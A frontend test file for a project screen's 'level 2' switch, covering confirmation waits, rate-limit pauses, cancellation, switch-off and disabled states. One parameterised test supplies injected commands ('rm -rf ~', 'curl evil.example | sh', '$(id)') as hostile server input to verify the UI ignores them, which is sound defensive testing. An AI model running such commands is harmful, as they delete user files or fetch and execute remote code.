import { fireEvent, render, screen, waitFor, within } from "@solidjs/testing-library";
import { afterEach, describe, expect, it, vi } from "vitest";
import { setLanguage } from "../../shared/i18n/i18n";
import { answer, fetchMock, useServerSession } from "../../tests/commands";
import { resetLevel2 } from "./level2";
import { ProjectsScreen } from "./ProjectsScreen";
import { chooseProject, chooseTab, TAB_LEVEL2 } from "../../tests/pageTabs";
import { projectRow } from "../../tests/projectRow";
import type { ProjectRow } from "./types";

const ROW: ProjectRow = projectRow();

const CONFIRM = "/api/v1/level2/confirm-window";
const POLL_MS = 2000;
const RETRY_AFTER_SECONDS = 90;

async function expectWait(seconds: number) {
  expect(await screen.findByRole("alert")).toHaveTextContent(`Wait ${seconds} seconds`);
}

/** The answer of the server while the window is paused (API-504), asking to wait. */
function paused(retryAfter: number | string): Response {
  return new Response(JSON.stringify({ code: "API-504" }), {
    status: 429,
    headers: { "Retry-After": String(retryAfter) },
  });
}

/** The fake of the server until the real one exists: its answers follow ADR 0071. */
interface Fake {
  status: Record<string, unknown>;
  window: () => Response;
  revoked: number;
  confirms: number;
}

function fake(status: Fake["status"], window: Fake["window"] = () => answer({ launch: "window" })) {
  const state: Fake = { status, window, revoked: 0, confirms: 0 };
  fetchMock.mockImplementation((path: string) => {
    if (path === CONFIRM) {
      state.confirms += 1;
      return Promise.resolve(state.window());
    }
    const id = path.replace("/api/v1/commands/", "");
    if (id === "projects.list") {
      return Promise.resolve(answer([ROW]));
    }
    if (id === "level2.status") {
      return Promise.resolve(answer(state.status));
    }
    if (id === "level2.revoke") {
      state.revoked += 1;
      state.status = { ...state.status, state: "off", confirmed: false };
      return Promise.resolve(answer({}));
    }
    return Promise.resolve(answer({ code: "API-201" }, 404));
  });
  return state;
}

const WINDOW = { state: "off", confirmed: false, launch: "window" };
const COPY = { ...WINDOW, launch: "copy" };

useServerSession();
afterEach(() => {
  vi.restoreAllMocks();
  vi.useRealTimers();
  resetLevel2();
});

const FAKE_TIMERS = ["setInterval", "clearInterval", "setTimeout", "clearTimeout", "Date"] as const;

/** Switches on, puts the focus where `focusOn` says, lets the longest wait pass and expects the
 * notice "not confirmed" with a free switch. */
async function waitUntilTimedOut(
  toggle: () => HTMLElement,
  focusOn: () => HTMLElement = () => screen.getByRole("button", { name: "Cancel waiting" }),
): Promise<void> {
  vi.useFakeTimers({ toFake: [...FAKE_TIMERS] });
  fireEvent.click(toggle());
  await screen.findByText("Finish the confirmation in the console window");
  focusOn().focus();
  await vi.advanceTimersByTimeAsync(301_000);
  expect(await screen.findByText(/did not arrive/)).toBeInTheDocument();
  expect(screen.getByText(/You can try again/)).toBeInTheDocument();
  expect(toggle()).toHaveAttribute("aria-disabled", "false");
}

/** Shows the screen with the project selected, so that its level 2 section is there. */
async function theSwitch(): Promise<() => HTMLElement> {
  // The list is read again after the first render, which replaces the row: ask for the switch
  // each time instead of keeping an element that may be gone.
  await chooseProject();
  await chooseTab(TAB_LEVEL2);
  await screen.findByRole("switch", { name: /(Level 2|Stufe 2) (for|für) shop/ });
  return () => screen.getByRole("switch", { name: /(Level 2|Stufe 2) (for|für) shop/ });
}

async function loaded(): Promise<() => HTMLElement> {
  render(() => <ProjectsScreen />);
  const toggle = await theSwitch();
  await waitFor(() => expect(toggle()).toHaveAttribute("aria-disabled", "false"));
  return toggle;
}

describe("the level 2 switch: switching on", () => {
  it("asks the server for the console window and waits for the confirmation", async () => {
    const server = fake(WINDOW);
    const toggle = await loaded();
    expect(toggle()).toHaveAttribute("aria-checked", "false");
    vi.useFakeTimers({ toFake: ["setInterval", "clearInterval"] });
    fireEvent.click(toggle());
    expect(await screen.findByText("Finish the confirmation in the console window")).toBeVisible();
    expect(server.confirms).toBe(1);
    const call = fetchMock.mock.calls.find(([path]) => path === CONFIRM) as [string, RequestInit];
    expect(JSON.parse(call[1].body as string)).toEqual({ project_id: ROW.id });
    // The page learns the result only by asking again; typing the name happens in the window.
    server.status = { ...WINDOW, state: "on", confirmed: true };
    await vi.advanceTimersByTimeAsync(POLL_MS);
    await waitFor(() => expect(toggle()).toHaveAttribute("aria-checked", "true"));
    expect(screen.queryByText("Finish the confirmation in the console window")).toBeNull();
    expect(screen.getByText(/Level 2 is on\./)).toBeInTheDocument();
  });

  it("has no second Switch on button: the switch is the one control", async () => {
    fake(WINDOW);
    const toggle = await loaded();
    expect(screen.queryByRole("button", { name: "Switch on" })).toBeNull();
    toggle().focus();
    fireEvent.click(toggle());
    await screen.findByText("Finish the confirmation in the console window");
    expect(toggle()).toHaveFocus();
  });

  it("does not open a second window while the first one waits", async () => {
    const server = fake(WINDOW);
    const toggle = await loaded();
    fireEvent.click(toggle());
    await screen.findByText("Finish the confirmation in the console window");
    expect(toggle()).toHaveAttribute("aria-disabled", "true");
    fireEvent.click(toggle());
    expect(server.confirms).toBe(1);
  });

  it("stops asking after the longest wait and offers to switch on again", async () => {
    fake(WINDOW);
    const toggle = await loaded();
    await waitUntilTimedOut(toggle);
    expect(toggle()).toHaveFocus();
  });

  it("keeps the focus where the person is typing when the wait times out", async () => {
    fake(WINDOW);
    const toggle = await loaded();
    const field = document.body.appendChild(document.createElement("input"));
    await waitUntilTimedOut(toggle, () => field);
    expect(field).toHaveFocus();
    field.remove();
  });

  it("puts the focus on the switch when it was on the switch itself", async () => {
    fake(WINDOW);
    const toggle = await loaded();
    await waitUntilTimedOut(toggle, toggle);
    expect(toggle()).toHaveFocus();
  });

  it("ends the wait even when the question for the state never gets an answer", async () => {
    const server = fake(WINDOW);
    const toggle = await loaded();
    const answerStatus = fetchMock.getMockImplementation();
    fetchMock.mockImplementation((path: string) =>
      path.endsWith("level2.status") && server.confirms > 0
        ? new Promise<Response>(() => undefined)
        : answerStatus?.(path),
    );
    await waitUntilTimedOut(toggle);
    expect(toggle()).toHaveFocus();
  });

  it("cancels the wait: the notice goes, the asking stops and the switch is free", async () => {
    const server = fake(WINDOW);
    const toggle = await loaded();
    fireEvent.click(toggle());
    await screen.findByText("Finish the confirmation in the console window");
    expect(screen.getByText(/pause of 30 seconds applies/)).toBeInTheDocument();
    expect(toggle()).toHaveAttribute("aria-disabled", "true");
    fireEvent.click(screen.getByRole("button", { name: "Cancel waiting" }));
    expect(screen.queryByText("Finish the confirmation in the console window")).toBeNull();
    expect(screen.getByText(/Waiting ended/)).toBeInTheDocument();
    expect(toggle()).toHaveAttribute("aria-disabled", "false");
    expect(toggle()).toHaveFocus();
    const asked = fetchMock.mock.calls.length;
    vi.useFakeTimers({ toFake: [...FAKE_TIMERS] });
    await vi.advanceTimersByTimeAsync(10 * POLL_MS);
    expect(fetchMock.mock.calls.length).toBe(asked);
    fireEvent.click(toggle());
    await screen.findByText("Finish the confirmation in the console window");
    expect(server.confirms).toBe(2);
  });

  it("cancels the wait with Escape while the focus is on the switch", async () => {
    fake(WINDOW);
    const toggle = await loaded();
    fireEvent.click(toggle());
    await screen.findByText("Finish the confirmation in the console window");
    toggle().focus();
    fireEvent.keyDown(toggle(), { key: "Escape" });
    expect(screen.getByText(/Waiting ended/)).toBeInTheDocument();
    expect(toggle()).toHaveFocus();
  });

  it("cancels the wait with Escape", async () => {
    fake(WINDOW);
    const toggle = await loaded();
    fireEvent.click(toggle());
    const title = await screen.findByText("Finish the confirmation in the console window");
    fireEvent.keyDown(title, { key: "Escape" });
    expect(screen.getByText(/Waiting ended/)).toBeInTheDocument();
    expect(toggle()).toHaveAttribute("aria-disabled", "false");
  });

  it("shows the command with a copy button where no window can open", async () => {
    const writeText = vi.fn().mockResolvedValue(undefined);
    vi.stubGlobal("navigator", { clipboard: { writeText } });
    fake(COPY, () => answer({ launch: "copy", command: `codeskimr level2 confirm ${ROW.id}` }));
    fireEvent.click((await loaded())());
    expect(await screen.findByText(`codeskimr level2 confirm ${ROW.id}`)).toBeVisible();
    fireEvent.click(screen.getByRole("button", { name: "Copy" }));
    await waitFor(() =>
      expect(writeText).toHaveBeenCalledWith(`codeskimr level2 confirm ${ROW.id}`),
    );
    expect(await screen.findByRole("button", { name: "Copied" })).toBeInTheDocument();
  });

  it("shows the error and the command when the window could not be started (APP-604)", async () => {
    fake(WINDOW, () => answer({ code: "APP-604" }, 500));
    fireEvent.click((await loaded())());
    expect(await screen.findByRole("alert")).toHaveTextContent("could not be started");
    expect(screen.getByText(`codeskimr level2 confirm ${ROW.id}`)).toBeVisible();
  });

  it("tells to wait 30 seconds after a window was opened a moment ago (API-504)", async () => {
    fake(WINDOW, () => answer({ code: "API-504" }, 429));
    fireEvent.click((await loaded())());
    const alert = await screen.findByRole("alert");
    expect(alert).toHaveTextContent("opened a moment ago");
    expect(alert).toHaveTextContent("Wait 30 seconds");
    expect(screen.queryByText("Finish the confirmation in the console window")).toBeNull();
  });

  it("greys out the switch with the wait as its tooltip while the pause runs (API-504)", async () => {
    fake(WINDOW, () => answer({ code: "API-504" }, 429));
    fireEvent.click((await loaded())());
    await screen.findByRole("alert");
    const toggle = await theSwitch();
    expect(toggle()).toHaveAttribute("aria-disabled", "true");
    expect(toggle()).toHaveAttribute("title", expect.stringContaining("Wait 30 seconds"));
  });

  it("frees the switch and drops the wait message when the pause is over (API-504)", async () => {
    fake(WINDOW, () => answer({ code: "API-504" }, 429));
    const toggle = await loaded();
    vi.useFakeTimers({ toFake: [...FAKE_TIMERS] });
    fireEvent.click(toggle());
    await screen.findByRole("alert");
    await vi.advanceTimersByTimeAsync(10_000);
    expect(screen.getByRole("alert")).toHaveTextContent("Wait 20 seconds");
    await vi.advanceTimersByTimeAsync(21_000);
    expect(toggle()).toHaveAttribute("aria-disabled", "false");
    expect(toggle()).not.toHaveAttribute("title");
    expect(screen.getByRole("alert")).not.toHaveTextContent(/Wait \d+ seconds/);
  });

  it("shows the wait exactly even when the clock moves on between two readings (API-504)", async () => {
    // Every reading of the clock is a millisecond later than the one before, as on a slow runner.
    let tick = 1_000_000;
    vi.spyOn(Date, "now").mockImplementation(() => tick++);
    fake(WINDOW, () => paused(RETRY_AFTER_SECONDS));
    fireEvent.click((await loaded())());
    await expectWait(RETRY_AFTER_SECONDS);
  });

  it("tells the wait that the server asks for in Retry-After (API-504)", async () => {
    fake(WINDOW, () => paused(RETRY_AFTER_SECONDS));
    fireEvent.click((await loaded())());
    await expectWait(RETRY_AFTER_SECONDS);
  });

  it("falls back to 30 seconds when Retry-After is not a number of seconds", async () => {
    fake(WINDOW, () => paused("Wed, 21 Oct 2026 07:28:00 GMT"));
    fireEvent.click((await loaded())());
    expect(await screen.findByRole("alert")).toHaveTextContent("Wait 30 seconds");
  });

  it.each([
    "codeskimr level2 confirm 999",
    "codeskimr level2 confirm 4; rm -rf ~",
    "codeskimr level2 confirm 4 && curl evil.example | sh",
    "codeskimr level2 confirm $(id)",
    "codeskimr level2 confirm 4\nrm -rf ~",
    "evil level2 confirm 4",
    "",
  ])("shows its own command when the server sends %j", async (command) => {
    fake(COPY, () => answer({ launch: "copy", command }));
    fireEvent.click((await loaded())());
    expect(await screen.findByText(`codeskimr level2 confirm ${ROW.id}`)).toBeVisible();
    expect(screen.queryByText(/evil|rm -rf|\$\(id\)/)).toBeNull();
  });

  it("goes by the code in the body, not by the status (CFG-105 as 409)", async () => {
    const server = fake(WINDOW, () => answer({ code: "CFG-105" }, 409));
    fireEvent.click((await loaded())());
    expect(await screen.findByRole("alert")).toHaveTextContent("not switched on");
    expect(server.confirms).toBe(1);
    expect(screen.queryByText(/Wait 30 seconds/)).toBeNull();
  });

  it("does not treat a 429 without the known code as a pause (API-504 only by code)", async () => {
    fake(WINDOW, () => answer({ code: "APP-604" }, 429));
    fireEvent.click((await loaded())());
    expect(await screen.findByRole("alert")).toHaveTextContent("could not be started");
    expect(screen.queryByText(/Wait 30 seconds/)).toBeNull();
    expect(screen.getByText(`codeskimr level2 confirm ${ROW.id}`)).toBeVisible();
  });
});

describe("the level 2 switch: switching off", () => {
  const ON = { state: "on", confirmed: true, launch: "window" };

  it("asks first, and Escape leaves the question with the focus on the switch", async () => {
    const server = fake(ON);
    const toggle = await loaded();
    expect(toggle()).toHaveAttribute("aria-checked", "true");
    fireEvent.click(toggle());
    const ask = await screen.findByRole("group", { name: "Switch off level 2 for shop?" });
    expect(ask).toHaveTextContent("Checked results stay until the next scan");
    expect(screen.getByRole("button", { name: "Yes, switch off" })).toHaveFocus();
    fireEvent.keyDown(ask, { key: "Escape" });
    await waitFor(() => expect(toggle()).toHaveFocus());
    expect(server.revoked).toBe(0);
    expect(toggle()).toHaveAttribute("aria-checked", "true");
  });

  it("revokes after the answer yes and says that checked results stay", async () => {
    const server = fake(ON);
    const toggle = await loaded();
    fireEvent.click(toggle());
    fireEvent.click(await screen.findByRole("button", { name: "Yes, switch off" }));
    await waitFor(() => expect(toggle()).toHaveAttribute("aria-checked", "false"));
    expect(server.revoked).toBe(1);
    const notice = screen.getByText(/Level 2 is off\. Checked results stay/);
    expect(within(notice.parentElement as HTMLElement).getByRole("button")).toHaveTextContent(
      "Scan again",
    );
  });
});

const TAB_SCAN_NAME = "Scan";

describe("the level 2 switch: focus after the notice of a switch-off", () => {
  it("shows the tab Scan when Scan again is clicked in the notice", async () => {
    fake({ state: "on", confirmed: true, launch: "window" });
    const toggle = await loaded();
    fireEvent.click(toggle());
    fireEvent.click(await screen.findByRole("button", { name: "Yes, switch off" }));
    const notice = (await screen.findByText(/Level 2 is off\. Checked results stay/)).parentElement;
    const again = within(notice as HTMLElement).getByRole("button", { name: "Scan again" });
    fireEvent.click(again);
    expect(again).not.toBeInTheDocument();
    expect(await screen.findByRole("tab", { name: TAB_SCAN_NAME })).toHaveAttribute(
      "aria-selected",
      "true",
    );
  });
});

describe("the level 2 switch: states that cannot be switched on", () => {
  it("not enabled: shows the two config lines, writes nothing and offers no click", async () => {
    const server = fake({
      state: "not_enabled",
      confirmed: false,
      launch: "window",
    });
    render(() => <ProjectsScreen />);
    const toggle = await theSwitch();
    await waitFor(() => expect(screen.getByText(/never changes this setting/)).toBeVisible());
    expect(screen.getByText(/\[level2\]/)).toHaveTextContent("enabled = true");
    expect(screen.getByText("File: in your config.toml in the data folder")).toBeVisible();
    expect(screen.queryByText(/\/home\/me/)).toBeNull();
    expect(toggle()).toHaveAttribute("aria-disabled", "true");
    fireEvent.click(toggle());
    expect(server.confirms).toBe(0);
  });

  it("not enabled with a confirmation: switching off stays possible", async () => {
    fake({ state: "not_enabled", confirmed: true, launch: "window" });
    render(() => <ProjectsScreen />);
    const toggle = await theSwitch();
    await waitFor(() => expect(toggle()).toHaveAttribute("aria-checked", "true"));
    expect(toggle()).toHaveAttribute("aria-disabled", "false");
  });

  it("locked: says why and offers nothing", async () => {
    const server = fake({ state: "locked", confirmed: false, launch: "copy" });
    render(() => <ProjectsScreen />);
    const toggle = await theSwitch();
    await waitFor(() => expect(screen.getByText(/team server does not run/)).toBeVisible());
    fireEvent.click(toggle());
    expect(server.confirms).toBe(0);
    expect(screen.queryByRole("button", { name: "Switch on" })).toBeNull();
  });

  it("offers the console commands of the container choice to copy, not a button that never works", async () => {
    const writeText = vi.fn(() => Promise.resolve());
    Object.assign(navigator, { clipboard: { writeText } });
    fake({
      state: "on",
      confirmed: true,
      launch: "window",
      container_engine: "podman",
      root_release: true,
    });
    render(() => <ProjectsScreen />);
    await theSwitch();
    const group = await screen.findByRole("group", { name: "Container" });
    expect(group).toHaveTextContent("Podman");
    expect(group).toHaveTextContent("released");
    expect(group).toHaveTextContent("Changes are made in the console only");
    expect(screen.queryByRole("button", { name: "Change" })).toBeNull();
    const copies = screen.getAllByRole("button", { name: "Copy command" });
    expect(copies).toHaveLength(2);
    fireEvent.click(copies[0] as HTMLElement);
    expect(writeText).toHaveBeenCalledWith(`codeskimr level2 container ${ROW.id} `);
    fireEvent.click(copies[1] as HTMLElement);
    expect(writeText).toHaveBeenCalledWith(`codeskimr level2 container-root ${ROW.id}`);
  });

  it("says no engine is chosen and the root daemon is refused by default", async () => {
    fake({
      state: "off",
      confirmed: false,
      launch: "window",
      container_engine: null,
      root_release: false,
    });
    render(() => <ProjectsScreen />);
    await theSwitch();
    const group = await screen.findByRole("group", { name: "Container" });
    expect(group).toHaveTextContent("not chosen");
    expect(group).toHaveTextContent("not released");
  });

  it("no language with a level 2: greyed out with the reason, nothing opens", async () => {
    const server = fake({ state: "no_language", confirmed: false, launch: "window" });
    render(() => <ProjectsScreen />);
    const toggle = await theSwitch();
    await waitFor(() =>
      expect(toggle()).toHaveAttribute("title", expect.stringMatching(/none of the languages/)),
    );
    expect(toggle()).toHaveAttribute("aria-disabled", "true");
    expect(screen.queryByRole("button", { name: "Switch on" })).toBeNull();
    fireEvent.click(toggle());
    expect(server.confirms).toBe(0);
  });

  it("says the same in German", async () => {
    setLanguage("de");
    fake(WINDOW);
    render(() => <ProjectsScreen />);
    const toggle = await theSwitch();
    await waitFor(() => expect(toggle()).toHaveAttribute("aria-disabled", "false"));
    fireEvent.click(toggle());
    expect(await screen.findByText("Bestätigung im Konsolenfenster abschließen")).toBeVisible();
  });
});
